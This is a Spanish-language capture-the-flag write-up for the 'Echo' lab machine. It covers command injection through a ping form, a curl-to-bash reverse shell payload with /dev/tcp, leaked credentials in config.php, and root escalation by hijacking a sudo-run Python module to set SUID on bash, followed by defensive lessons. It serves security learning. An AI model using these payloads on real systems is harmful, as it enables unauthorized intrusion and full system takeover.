---
title: "Echo — TryHackMyVM"
machine: Echo
platform: TryHackMyVM
os: Linux
difficulty: Easy
vector: "OS Command Injection (ping form) → config.php creds leak → SSH → Python module hijacking via sudo"
tags: [os-command-injection, web, php, creds-leak, ssh, python, module-hijacking, sudo-privesc]
---

Máquina de TryHackMyVM enfocada en inyección de comandos OS a través de un formulario web mal filtrado, fuga de credenciales en archivos de configuración y escalada de privilegios mediante secuestro de módulos de Python (Module Hijacking).
<!--more-->

## 1. Reconocimiento

Identificar la `IP` de la maquina

``` bash
arp-scan -I eth0 --localnet
```

```text
Interface: eth0, type: EN10MB, MAC: 08:00:27:63:b0:05, IPv4: 10.20.2.4
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.20.2.1       52:55:0a:14:02:01       (Unknown: locally administered)
10.20.2.2       08:00:27:98:80:8a       PCS Systemtechnik GmbH
10.20.2.12      08:00:27:39:ec:ec       PCS Systemtechnik GmbH
```

En este caso, la IP que vamos a auditar es la `10.20.2.12`, mediante `nmap` realizamos un escaneo para detectar puertos abiertos.

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.20.2.12 -oG allPorts
```

```text
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
MAC Address: 08:00:27:39:EC:EC (Oracle VirtualBox virtual NIC)
```

## 2. Enumeración

De la salida anterior podemos observar que se encuentran abiertos los puertos `22,80` , trataremos de descubrir si existe más información que nos permita encontrar alguna vulnerabilidad.

```bash
nmap -sCV -p22,80 10.20.2.12
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.66 ((Ubuntu))
|_http-server-header: Apache/2.4.66 (Ubuntu)
|_http-title: Echo Diagnostics | Network Appliance
| http-robots.txt: 2 disallowed entries 
|_/backups/ /config.php
MAC Address: 08:00:27:39:EC:EC (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Bien, como podemos observar, no hay información acerca de alguna vulnerabilidad conocida que podamos detectar a través de los scripts de `nmap`, sin embargo vemos que en el puerto `80` se encuentra una aplicación web y aparece algo interesante la ruta `/backups/` y `/config.php`. Podemos ejecutar alguna herramienta para descubrimiento de archivos y directorios accesibles como `dirsearch` para confirmar estos hallazgos.

```bash
dirsearch -u http://10.20.2.12
```

Y vemos que efectivamente se puede acceder desde el navegador a los siguientes recursos:

```text
...
[23:28:01] 200 -  482B  - /backups/                                         
[23:28:04] 200 -    0B  - /config.php                                       
[23:28:32] 200 -  101B  - /robots.txt
...
```

El siguiente paso obligado será abrir un navegador web para acceder a la IP que estamos auditando e investigar los recursos encontrados. 

- Pagina web:

![web]({{'/assets/img/echo/01-web.png'|relative_url}})

- Acceso a `/backups/`:

![web]({{'/assets/img/echo/02-backups.png'|relative_url}})

![web]({{'/assets/img/echo/03-note.png'|relative_url}})

>En este archivo encontramos una nota muy interesante, afirma que la utilidad o programa `echo-report` que se encuentra en la ruta `/usr/local/bin` se ha configurado para que se ejecute con acceso `sudo`, es decir con privilegios de usuario administrador. Esto será de suma importancia una ves que encontremos la manera de acceder al sistema.

Pagina vacía, elemento de distracción.

- Acceso a `/robots.txt`

![web]({{'/assets/img/echo/04-robots.png'|relative_url}})

Especie de nota para recordar que se deben deshabilitar los accesos antes analizados.

Volvamos a la pagina web, tenemos un formulario y una tarjeta con información: 
- Administrador del sistema: `Clara (clara@echo.hmv)` 
- Servicio de reporte: `/usr/local/bin/echo-report` 
- Filtro de seguridad: `Regex Level 1 (strict)` 

Pero algo más interesante esta en el formulario, ya que permite ejecutar un `Ping` hacia el propio servidor o hacia `IPs` de la misma red.

Vamos aprobar si esta aplicación es vulnerable a inyección de comandos __OS Command Injection, [CWE-78](https://cwe.mitre.org/data/definitions/78.html)__, desde el formulario que envía `ping`, usaremos el siguiente comando:

```bash
ping 127.0.0.1 | id
```

Obtenemos la siguiente salida:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Como vemos el comando `id` se ejecuta correctamente, ahora podemos hacer varias cosas, por ejemplo ver la ruta exacta en la que estamos o listar los archivos en el directorio actual, hagamos lo segundo.

```bash
ping 127.0.0.1 | ls -la .
```

```text
total 32
drwxr-xr-x 3 www-data www-data 4096 Sep 10 13:17 .
drwxr-xr-x 3 root     root     4096 Sep 10 13:15 ..
drwxr-xr-x 2 www-data www-data 4096 Sep 10 13:17 backups
-rwxr-xr-x 1 www-data www-data  331 Sep 10 13:17 config.php
-rwxr-xr-x 1 www-data www-data 9584 Sep 10 13:17 index.php
-rwxr-xr-x 1 www-data www-data   92 Sep 10 13:17 robots.txt
```

Para darnos una idea más clara de como se esta procesando el texto que se envía en el formulario podemos leer `index.php`, para ver si podemos generar un comando de carga útil para obtener acceso a la maquina mediante una `reverse shell`.

```bash
ping 127.0.0.1 | cat index.php
```

```text
...
if (empty($target)) {
        $output = "[-] Error: Target host or IP address is required.";
    } elseif (preg_match('/[;]/', $target)) {
        $output = "[-] Security Warning: Semicolons and backticks are strictly filtered by the Echo Network Appliance.";
    } else {
        $cmd = "ping -c " . $count . " " . $target . " 2>&1";
        $output = shell_exec($cmd);
    }
...
```

Como podemos ver en este fragmento del script de `PHP` la seguridad es muy limitada, prácticamente solo verifica punto y coma y corchetes, de ahí en mas podemos ejecutar básicamente cualquier comando.

## 3. Acceso

Vamos a intentar lo siguiente: en nuestra maquina vamos a crear un archivo que se llame `shell.sh` con el siguiente contenido.

__shell.sh__

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.20.2.4/4444 0>&1
```

Ahora en el mismo directorio levantamos un servidor web con  `python` para que el script este disponible.

```bash
python3 -m http.server 80
```

Y en otra terminal abrimos el puerto `4444` para que este a la escucha con `nc`.

```bash
nc -lvnp 4444
```

Bien ahora tenemos todo listo, lo unico que tenemos que hacer desde el formulario vulnerable, es ejecutar `curl` para acceder al script malicioso y pasarlo mediante una `pipe` a `bash` para obtener la `shell inversa`.

__En el formulario__

```bash
127.0.0.1 | curl 10.20.2.4/shell.sh | bash
```

Y si todo salió bien, ahora tenemos acceso a una `shell` remota.

```text
connect to [10.20.2.4] from (UNKNOWN) [10.20.2.12] 59772
bash: cannot set terminal process group (18188): Inappropriate ioctl for device
bash: no job control in this shell
bash-5.3$ 
```

Si ejecutamos `id`, obtenemos:

```bash
bash-5.3$ id
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

y con `pwd` :

```bash
bash-5.3$ pwd
pwd
/var/www/html
```

Listemos lo que hay en el directorio

```bash
bash-5.3$ ls -l
ls -l
total 24
drwxr-xr-x 2 www-data www-data 4096 Sep 10 13:17 backups
-rwxr-xr-x 1 www-data www-data  331 Sep 10 13:17 config.php
-rwxr-xr-x 1 www-data www-data 9584 Sep 10 13:17 index.php
-rwxr-xr-x 1 www-data www-data   92 Sep 10 13:17 robots.txt
```

Ahora analicemos el contenido de `config.php`, para verificar si podemos obtener información valiosa.

```bash
bash-5.3$ cat config.php
```

```php
<?php
// Echo Appliance Database & Administration Configuration
// Maintainer: clara@echo.hmv

define('DB_HOST', 'localhost');
define('DB_PORT', 3306);
define('DB_USER', 'clara');
define('DB_PASS', 'EchoSummer2026!');
define('DB_NAME', 'echo_diagnostics');

define('SYSTEM_ADMIN', 'clara');
define('ENVIRONMENT', 'production');
?>
```

Aquí podemos ver información para acceder a una base de datos, sin embargo algo mas interesante esta en:
- **DB_USER**: clara
- **DB_PASS**: EchoSummer2026!

Si recordamos anteriormente ya teníamos indicios de un usuario de sistema llamado <mark>clara</mark> .

Tratemos de conectarnos por `ssh`.

```bash
ssh clara@10.20.2.12
```

Insertamos el password que hemos encontrado y obtenemos.

```bash
-bash-5.3$ whoami
clara
```

Como vemos logramos entrar con el usuario clara. Si listamos lo que hay en el directorio, encontraremos un archivo llamado <mark>user.txt</mark> quizá el contenido nos interese.

## 4. Escalada de privilegios

Ahora es momento de ver como convertirnos en usuario `root`, recordemos que anteriormente también ya teníamos indicios de esto. Para recordar un poco ejecutemos el comando `id`.

```bash
-bash-5.3$ id
uid=1001(clara) gid=1002(clara) groups=1002(clara),1001(devs)
```

Como vemos `clara` pertenece al grupo `devs`, y en la nota que encontramos en el proceso de enumeración se leía que los usuarios de este grupo, pueden ejecutar como `root` la utilidad `echo-report` sin necesidad de contraseña en la ruta `/usr/local/bin`. Esto lo podemos comprobar con `sudo -l`

```bash
--bash-5.3$ sudo -l
User clara may run the following commands on echo:
    (ALL : ALL) NOPASSWD: /usr/local/bin/echo-report
```

Veamos entonces los permisos que tiene el archivo, para saber que podemos hacer con el.

```bash
-bash-5.3$ ls -l /usr/local/bin/echo-report 
-rwxr-xr-x 1 root root 523 Sep 10 13:17 /usr/local/bin/echo-report
```

Podemos leer (r) y ejecutar (x), pero no modificarlo

```bash
-bash-5.3$ cat /usr/local/bin/echo-report
```

```python
#!/usr/bin/env python3
import os
import sys

# Load internal reporting module
sys.path.insert(0, "/opt/echo")

try:
    import reporter
except ImportError as err:
    print(f"[-] Critical Error: Failed to import reporter module: {err}")
    sys.exit(1)

def main():
    print("==================================================")
    print("     Echo Appliance - System Diagnostics Summary  ")
    print("==================================================")
    reporter.run_report()

if __name__ == "__main__":
    main()

```

Aquí podemos observar varias cosas:
- El script de Python importa la librería de sistema `import os`. Esto nos permite ejecutar `bash`, por ejemplo.
- Después, carga una ruta interna del propio sistema, la cual si podemos controlar `/opt/echo`.
- Dentro del bloque `try`, importa un modulo llamado `reporter`, el cual posiblemente se encuentre en la ruta antes mencionada.

Podemos analizar los premisos que tiene la carpeta `echo`.

```bash
-bash-5.3$ ls -ld /opt/echo/
drwxrwxr-x 3 root devs 4096 Nov  1 02:08 /opt/echo/
```

Vemos que pertenece al usuario `root`, el cual tiene todos los permisos, pero adicionalmente pertenece al grupo `devs`, nuevamente con todos los permisos, si recordamos es el mismo grupo al que pertenece el usuario `clara`, que es con el que estamos interactuando actualmente, esto quiere decir que tenemos permisos de escritura en este directorio. Listemos su contenido.

```bash
-bash-5.3$ ls -l /opt/echo/
total 12
drwxr-xr-x 2 root  root  4096 Nov  1 02:09 __pycache__
-rw-rw-r-- 1 root  devs   151 Nov  1 02:08 reporter.py
```

Como vemos dentro de la carpeta esta el modulo que importa la utilidad `echo-report`. Veamos su contenido.

```bash
-bash-5.3$ cat /opt/echo/reporter.py
```

```python
import os
import subprocess

def run_report():
    print("[*] Running network diagnostic checks...")
    subprocess.run(["ip", "-brief", "address"])
    print("\n[*] System memory utilization:")
    subprocess.run(["free", "-h"])
    print("\n[*] System uptime:")
    subprocess.run(["uptime"])
    print("\n[+] Diagnostic report completed successfully.")
```

Como vemos este script también importa la librería `os` y además la librería `subprocess`, la cual permite que se ejecuten comandos. Vamos a secuestrar este modulo y sobre escribirlo para convertirlo en una carga útil para la escalada de privilegios.

El código debe quedar de la siguiente manera.

```python
import os
import subprocess

def run_report():
    print("[!] Sistema comprometido satisfactoriamente SUID activo ...")
    subprocess.run(["chmod", "u+s", "/bin/bash"])
```

Lo que hace este código es activar `SUID` en `bash` para poder ejecutarlo como usuario `root`,. Ahora ejecutamos la utilidad `echo-report`.

```bash
-bash-5.3$ sudo /usr/local/bin/echo-report 
==================================================
     Echo Appliance - System Diagnostics Summary  
==================================================
[!] Sistema comprometido satisfactoriamente SUID activo ...
```

Obtenemos el mensaje de que `SUID` se ha activado ahora simplemente ejecutemos `bash`, con privilegios para escalar a usuario `root`.

```bash
-bash-5.3$ bash -p
```

Si hacemos un `id`, obtenemos.

```bash
bash-5.3# id
uid=1001(clara) gid=1002(clara) euid=0(root) groups=1002(clara),1001(devs)
```

Como vemos el `prompt` cambio al de usuario `root`, y podemos verificar que el `Effective User ID (euid=0(root)` es del usuario `root`. No es una escalada de privilegios completa porque el usuario sigue siendo `clara`, sin embargo la terminal se eta ejecutando con privilegios elevados, esto es suficiente para poder leer el contenido de la carpeta `root`. Si vemos su contenido encontramos.

```bash
bash-5.3# ls -l /root/
total 16
-rw------- 1 root root   38 Sep 10 13:17 root.txt
drwx------ 3 root root 4096 Sep  6 10:43 snap
-r-xr-xr-x 1 root root 7037 Sep  6 10:43 vboxpostinstall.sh
```

Probablemente el archivo `root.txt`, contenga lo que estamos buscando...

## 5. Lecciones Aprendidas

- **OS Command Injection y Filtros Débiles:** Los filtros de seguridad basados en listas negras (como bloquear `;` y " ' ") son inútiles si se olvidan otros separadores de comandos como la pipe (`|`). Para ejecutar comandos del sistema desde una web, siempre se deben usar listas blancas (allowlists) o APIs seguras, nunca concatenar inputs directamente en `shell_exec()`.
- **Credenciales Hardcodeadas:** Almacenar contraseñas en texto plano en archivos de configuración accesibles por el servidor web (como `config.php`) es un error crítico. Un simple `cat` a través de una inyección de comandos expone todo el sistema.
- **Python Module Hijacking (Secuestro de Módulos):** El script `echo-report` importaba un módulo desde una ruta con permisos de escritura para el grupo (`/opt/echo`). Al tener permisos `sudo` sobre el script principal, sobrescribir el módulo importado (`reporter.py`) permitió inyectar código y escalar a `root`. 
- **Sudo y Permisos de Directorios:** Ejecutar scripts de Python con privilegios de `root` sin aislar el entorno es peligroso. Siempre validar los permisos de los directorios de los módulos importados, usar rutas absolutas y evitar que usuarios no privilegiados puedan escribir en las rutas de `sys.path`.

## 🎯 Attack Path

<div class="attack-path-graph">
  <div class="ap-node">
    <div class="ap-icon">1</div>
    <div class="ap-label">
      <span class="technique">OS Command<br>Injection</span>
      <span class="target">ping form</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">2</div>
    <div class="ap-label">
      <span class="technique">Creds Leak</span>
      <span class="target">config.php</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">3</div>
    <div class="ap-label">
      <span class="technique">SSH Access</span>
      <span class="target">clara</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node">
    <div class="ap-icon">4</div>
    <div class="ap-label">
      <span class="technique">Module<br>Hijacking</span>
      <span class="target">sudo echo-report</span>
    </div>
  </div>
  <div class="ap-arrow">→</div>
  <div class="ap-node ap-root">
    <div class="ap-icon">👑</div>
    <div class="ap-label">ROOT</div>
  </div>
</div>
